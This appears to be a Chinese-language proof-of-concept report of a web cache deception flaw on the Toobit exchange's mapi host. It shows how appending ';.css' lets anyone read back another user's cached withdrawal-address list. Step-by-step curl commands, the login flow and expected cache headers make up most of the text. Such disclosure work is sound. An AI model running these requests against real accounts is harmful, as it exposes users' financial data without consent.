# Toobit mapi ";.css" 缓存欺骗 → 匿名回读提币地址簿

## 0. 结论一句话
mapi.toobit.com 的 Cloudflare Transform 规则把 `;.css` 后缀响应改写为
`Cache-Control: public, max-age=14400` + `Content-Disposition: inline;filename=f.txt`，
使得需要新鲜 au_token 的 `/capi/v1/withdraw/address_list` 的 200 鉴权响应被真实写入边缘缓存（MISS），
任意无 Cookie 客户端请求同一 URL 即拿到与会话体逐字节相同的响应（HIT, age≥1）。
缓存键包含完整 query（`c_token` + `r`），因此利用前提是掌握受害者那条确切 URL，不能按路径盲读。

## 1. 前置条件
1. **一个有效登录会话**：Cookie 里同时有 `c_token` 与新鲜的 `au_token`
   （`au_token` 含 `_time`，分钟级过期；登录后立刻用，勿让页面自发请求先消耗掉）。
   - `POST https://bapi.toobit.com/capi/user/authorize`（multipart: username / password / captcha_response）
     → `200 {"need2FA":true}`
   - `POST https://bapi.toobit.com/capi/user/authorize_advance`（GA TOTP）
     → `Set-Cookie: c_token=…; au_token=…`
   - query 中的 `c_token` 与 Cookie 同值（`/capi` GET 不强制 `tb-*` 签名）。
2. 目标 vhost 的边缘对静态后缀应用 public 缓存（本例 **mapi 有**；同公司 **bapi 当前为关闭态**，
   同一公司不同 vhost 必须各自实测）。
3. 真实 DNS 直连、**不走代理**：`curl --noproxy '*'`，UA 固定（如 `ARTEX_UA`）。
4. 缓存欺骗的常规前提：受害者的浏览器（或任意已登录客户端）先在被投毒的那条带 `;.css` 后缀 URL 上发过一次请求。
   自测时用自控账号自己写、自己匿名读即可完整取证机制。

## 2. 四步取证（缺一不可）

设 `CT=<c_token>`。

### Step 1 基线：端点本身无缓存（DYNAMIC）
```bash
curl --noproxy '*' -sS -D- -o- -b jar.txt \
  "https://mapi.toobit.com/capi/v1/withdraw/address_list?c_token=$CT&r=qa_probe_base"
```
期望：`HTTP/2 200`、len=2、body=`[]`、`cf-cache-status: DYNAMIC`、**无** `Cache-Control`。

### Step 2 后缀变体：写缓存（MISS + public 4h）
```bash
curl --noproxy '*' -sS -D- -o /tmp/b_css -b jar.txt \
  "https://mapi.toobit.com/capi/v1/withdraw/address_list;.css?c_token=$CT&r=qa_probe_css"
```
期望：
```
HTTP/2 200
cache-control: public, max-age=14400
expires: <+4h>
content-disposition: inline;filename=f.txt
cf-cache-status: MISS        <-- 本次写入边缘
```
body 与 Step 1 逐字节相同。

### Step 3 匿名回读：无任何凭据拿到同一响应
```bash
curl --noproxy '*' -sS -D- -o /tmp/b_anon \
  "https://mapi.toobit.com/capi/v1/withdraw/address_list;.css?c_token=$CT&r=qa_probe_css"
```
期望：`200`、`cf-cache-status: HIT`、`age: 1`（≥1）、
body 与 Step 2 的 sha256 完全一致、`traceid` 与 Step 2 相同。
```bash
sha256sum /tmp/b_css /tmp/b_anon   # 两行 hash 必须相同
```

### Step 4 缓存键边界：证明不能盲读
```bash
# (a) 匿名，仅改 r
curl --noproxy '*' -sS -D- -o- \
  "https://mapi.toobit.com/capi/v1/withdraw/address_list;.css?c_token=$CT&r=qa_probe_other"
# (b) 匿名，去掉全部 query
curl --noproxy '*' -sS -D- -o- \
  "https://mapi.toobit.com/capi/v1/withdraw/address_list;.css"
```
期望两条都：`HTTP/2 400` len=65 `{"code":30000,"msg":"Authentication failed. Please log in again"}`、
`cf-cache-status: validate control`。

⇒ 缓存键 = 完整 URL（含 query），受害者请求里的 `c_token` 与 `r` 都必须已知；
**若此处仍 HIT，说明按路径缓存，危害显著升级（可盲扫）。**

## 3. 判据速记
| 观察 | 结论 |
|---|---|
| 基线 DYNAMIC、无 Cache-Control | 端点本身未缓存（对照合格） |
| `;.css` 带 Cookie → 200 + public,max-age=14400 + **MISS** | CF Transform 规则命中并落缓存 |
| 无 Cookie 同 URL → 200 + **HIT** + sha 相同 | **缓存欺骗成立，匿名可读** |
| 无 Cookie 同路径但换 query → 400/30000 | 缓存键含 query，需受害者确切 URL |
| `;.css` 返回 public 头但 `validate control` | 源站 no-store 生效，未落缓存 = 不成立 |

## 4. 失败时的常见原因
- **au_token 不新鲜** → 一律 400/30000，最容易被误判成「没有此漏洞」。登录后 60s 内先验活：
  `GET /capi/v1/user/get_base_info?c_token=$CT`，200 + len≈1183 即新鲜。
- **带了失效凭据的 30000** 会 `Set-Cookie` 清空会话 cookie（销毁式登出）——别在真实会话上反复打；
  但 **匿名** 的 30000 不烧会话（回测 get_base_info 仍 200 并刷新 `au_token_v2`）。
- **走系统代理 / 改 DNS** → 命中别的边缘或 CF 质询，拿不到 MISS/HIT 语义，必须 `--noproxy '*'`。
- **URL 被手工重排或丢参数** → 缓存键变化，必然 400，不是漏洞消失。
- **在 bapi 或源站上测** → 各 vhost 规则不同，bapi 当前未开该 Transform。

## 5. 同批端点结果（省得重跑）
- `/capi/v1/deposit/address`、`/capi/v1/asset/deposit/address`：基线 400 `code=30002`（缺 currency/chain，**非鉴权**）→ 先补参再测。
- `/capi/v1/deposit/cards`：基线 200 但源站 `Cache-Control: no-store`；`;.css` 虽被改写 public,max-age=14400，但 `cf-cache-status: validate control` **未落缓存**（有效防护，不要当漏洞报）。
- `/bapi/v1/user/api-keys`：未测（额度/风控考虑）。

## 6. 实证边界（如实）
本次自控账号（uid=668541229）的提币地址簿为空数组 `[]`，
取到的「敏感地址」条数为 0；机制（鉴权体 → 4h 公共缓存 → 匿名逐字节回读）已完整取证。
若受害账号地址簿非空，同法将回读到其提币地址、链、备注等字段。

## 7. 证伪条件
若 (a) `;.css` 变体下一次返回非 HIT 或不再带 `public,max-age`，
(b) 匿名回读体 sha256 与会话体不一致，或 (c) 匿名回读返回 400/30000
⇒ 本条对该目标作废。
